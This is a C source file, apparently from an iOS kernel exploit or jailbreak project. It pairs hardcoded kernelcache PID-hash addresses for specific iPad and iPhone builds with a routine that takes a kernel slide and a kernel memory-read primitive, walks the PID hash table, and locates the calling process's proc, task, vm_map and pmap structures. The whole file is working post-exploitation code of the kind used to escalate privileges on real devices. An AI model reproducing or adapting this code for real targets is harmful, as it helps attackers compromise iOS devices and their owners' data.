#include "EagleTerminusSelfIdentityCore.h"

#include <limits.h>
#include <stddef.h>
#include <string.h>

// Exact-build constants from Terminus 0d8a848 sources/krw/krw.m:212-234,
// 4839-4893 and PR #15 (ae75bf8d2dc953b8dfd2ffc2cd852a90fe83aeb0)
// offsets_24a94425.h / device_profiles/iphone16,2-24a446.json. All three
// routes share the 39-bit 0xfffffff... VA and xnu-8792 proc/proc_ro/task
// layout, with independently resolved kernelcache PID-hash descriptors.
static const uint64_t kIPadPIDHashDescriptor = UINT64_C(0xfffffff00b4642e8);
static const uint64_t kIPhonePIDHashDescriptor = UINT64_C(0xfffffff00acff058);
static const uint64_t kIPhone16_2_24A446PIDHashDescriptor =
    UINT64_C(0xfffffff00b3a4208);
static const uint64_t kSocketPointerMask = UINT64_C(0x7fffffffff);
static const uint64_t kSocketPointerSign = UINT64_C(0x4000000000);
static const uint64_t kKernelPageMask = UINT64_C(0x3fff);
static const uint32_t kMaximumReads = 64;

EagleTerminusSelfProfile EagleTerminusSelfProfileForTarget(
    const char *machine, const char *build) {
    if (!machine || !build) return EagleTerminusSelfProfileNone;
    if (strcmp(build, "24B156") == 0) {
        if (strcmp(machine, "iPad16,1") == 0)
            return EagleTerminusSelfProfileIPad16_1_24B156;
        if (strcmp(machine, "iPhone12,8") == 0)
            return EagleTerminusSelfProfileIPhone12_8_24B156;
        return EagleTerminusSelfProfileNone;
    }
    if (strcmp(build, "24A446") == 0 &&
        strcmp(machine, "iPhone16,2") == 0) {
        return EagleTerminusSelfProfileIPhone16_2_24A446;
    }
    return EagleTerminusSelfProfileNone;
}

static uint64_t SocketPointer(uint64_t raw) {
    uint64_t value = raw & kSocketPointerMask;
    return (value & kSocketPointerSign) ? value | ~kSocketPointerMask : value;
}

static bool IsSocketPointer(uint64_t value) {
    return value != 0 &&
        (value & UINT64_C(0xffffff8000000000)) ==
            UINT64_C(0xffffff8000000000);
}

static uint32_t SocketPIDHash(uint32_t pid) {
    pid ^= pid >> 16;
    pid *= UINT32_C(0x7feb352d);
    pid ^= pid >> 15;
    pid *= UINT32_C(0x846ca68b);
    pid ^= pid >> 16;
    return pid;
}

static EagleTerminusSelfIdentityProof Failure(
    EagleTerminusSelfIdentityProof proof,
    EagleTerminusSelfIdentityStatus status,
    const char *stage,
    int nativeStatus) {
    proof.status = status;
    proof.stage = stage;
    proof.nativeStatus = nativeStatus;
    proof.selfProc = 0;
    proof.selfTask = 0;
    return proof;
}

static bool ReadWord(EagleTerminusSelfIdentityProof *proof,
                     EagleTerminusSelfRead64 reader,
                     void *context,
                     uint64_t address,
                     uint64_t *value,
                     const char *stage) {
    if (!IsSocketPointer(address) || (address & 7) != 0 ||
        proof->readCount >= kMaximumReads) {
        *proof = Failure(*proof, EagleTerminusSelfIdentityInvalidPointer,
                         stage, 0);
        return false;
    }
    uint64_t observed = 0;
    int status = reader(address, &observed, context);
    if (status != 0) {
        *proof = Failure(*proof, EagleTerminusSelfIdentityReadFailed,
                         stage, status);
        return false;
    }
    proof->readCount++;
    *value = observed;
    return true;
}

static bool ReadPointer(EagleTerminusSelfIdentityProof *proof,
                        EagleTerminusSelfRead64 reader,
                        void *context,
                        uint64_t base,
                        uint64_t offset,
                        uint64_t *value,
                        const char *stage) {
    uint64_t address = 0;
    if (__builtin_add_overflow(base, offset, &address)) {
        *proof = Failure(*proof, EagleTerminusSelfIdentityInvalidPointer,
                         stage, 0);
        return false;
    }
    uint64_t raw = 0;
    if (!ReadWord(proof, reader, context, address, &raw, stage)) return false;
    *value = SocketPointer(raw);
    if (!IsSocketPointer(*value)) {
        *proof = Failure(*proof, EagleTerminusSelfIdentityInvalidPointer,
                         stage, 0);
        return false;
    }
    return true;
}

EagleTerminusSelfIdentityProof EagleTerminusResolveSelfIdentity24B156(
    EagleTerminusSelfProfile profile,
    uint64_t kernelSlide,
    pid_t expectedPID,
    EagleTerminusSelfRead64 read64,
    void *context) {
    EagleTerminusSelfIdentityProof proof = {
        .status = EagleTerminusSelfIdentityInvalidArgument,
        .stage = "arguments",
    };
    uint64_t staticDescriptor = 0;
    switch (profile) {
    case EagleTerminusSelfProfileIPad16_1_24B156:
        staticDescriptor = kIPadPIDHashDescriptor;
        break;
    case EagleTerminusSelfProfileIPhone12_8_24B156:
        staticDescriptor = kIPhonePIDHashDescriptor;
        break;
    case EagleTerminusSelfProfileIPhone16_2_24A446:
        staticDescriptor = kIPhone16_2_24A446PIDHashDescriptor;
        break;
    default:
        return Failure(proof, EagleTerminusSelfIdentityUnsupportedTarget,
                       "target", 0);
    }
    if (!read64 || expectedPID <= 0) return proof;

    uint64_t descriptorAddress = 0;
    if (__builtin_add_overflow(staticDescriptor, kernelSlide,
                               &descriptorAddress))
        return Failure(proof, EagleTerminusSelfIdentityInvalidDescriptor,
                       "pid-hash-address", 0);
    uint64_t descriptor = 0;
    if (!ReadWord(&proof, read64, context, descriptorAddress,
                  &descriptor, "pid-hash-descriptor")) return proof;
    unsigned shift = (unsigned)((descriptor >> 48) & 0xff);
    if (shift < 32 || shift > 63)
        return Failure(proof, EagleTerminusSelfIdentityInvalidDescriptor,
                       "pid-hash-shift", 0);
    uint64_t mask = UINT64_MAX >> shift;
    uint64_t table = descriptor | UINT64_C(0x00ff000000000000);
    uint64_t index = SocketPIDHash((uint32_t)expectedPID) & mask;
    if (mask < 7 || mask > UINT32_MAX ||
        (mask & (mask + 1)) != 0 ||
        !IsSocketPointer(table) || (table & 7) != 0 ||
        index + 5 > mask)
        return Failure(proof, EagleTerminusSelfIdentityInvalidDescriptor,
                       "pid-hash-table", 0);
    uint64_t bucket = 0;
    if (__builtin_mul_overflow(index, UINT64_C(8), &bucket) ||
        __builtin_add_overflow(table, bucket, &bucket))
        return Failure(proof, EagleTerminusSelfIdentityInvalidDescriptor,
                       "pid-hash-bucket", 0);

    uint64_t rawLink = 0;
    if (!ReadWord(&proof, read64, context, bucket,
                  &rawLink, "pid-hash-bucket")) return proof;
    uint64_t selfProc = 0;
    for (unsigned depth = 0; depth < 16 && rawLink != 0; ++depth) {
        uint64_t link = SocketPointer(rawLink);
        if (!IsSocketPointer(link) || (link & 7) != 0 || link < 0xa0)
            return Failure(proof, EagleTerminusSelfIdentityInvalidPointer,
                           "pid-hash-link", 0);
        uint64_t pidWord = 0;
        if (!ReadWord(&proof, read64, context, link - 0x40,
                      &pidWord, "proc-pid")) return proof;
        if ((uint32_t)pidWord == (uint32_t)expectedPID) {
            selfProc = link - 0xa0;
            break;
        }
        if (!ReadWord(&proof, read64, context, link,
                      &rawLink, "pid-hash-collision")) return proof;
    }
    if (!IsSocketPointer(selfProc))
        return Failure(proof, EagleTerminusSelfIdentityPIDNotFound,
                       "proc-pid-match", 0);

    uint64_t procRO = 0, task = 0, map = 0, pmap = 0;
    if (!ReadPointer(&proof, read64, context, selfProc, 0x18,
                     &procRO, "proc-ro") ||
        !ReadPointer(&proof, read64, context, procRO, 0x8,
                     &task, "proc-task") ||
        !ReadPointer(&proof, read64, context, task, 0x28,
                     &map, "task-map") ||
        !ReadPointer(&proof, read64, context, map, 0x58,
                     &pmap, "map-pmap")) return proof;
    uint64_t rootVA = 0, rootPA = 0;
    if (!ReadWord(&proof, read64, context, pmap,
                  &rootVA, "pmap-root-va") ||
        !ReadWord(&proof, read64, context, pmap + 8,
                  &rootPA, "pmap-root-pa")) return proof;
    rootVA = SocketPointer(rootVA);
    if (!IsSocketPointer(rootVA) || rootPA == 0 ||
        (rootVA & kKernelPageMask) != (rootPA & kKernelPageMask))
        return Failure(proof, EagleTerminusSelfIdentityInvalidTaskChain,
                       "pmap-root-pair", 0);

    proof.status = EagleTerminusSelfIdentityOK;
    proof.stage = "verified-self-proc-task";
    proof.selfProc = selfProc;
    proof.selfTask = task;
    return proof;
}
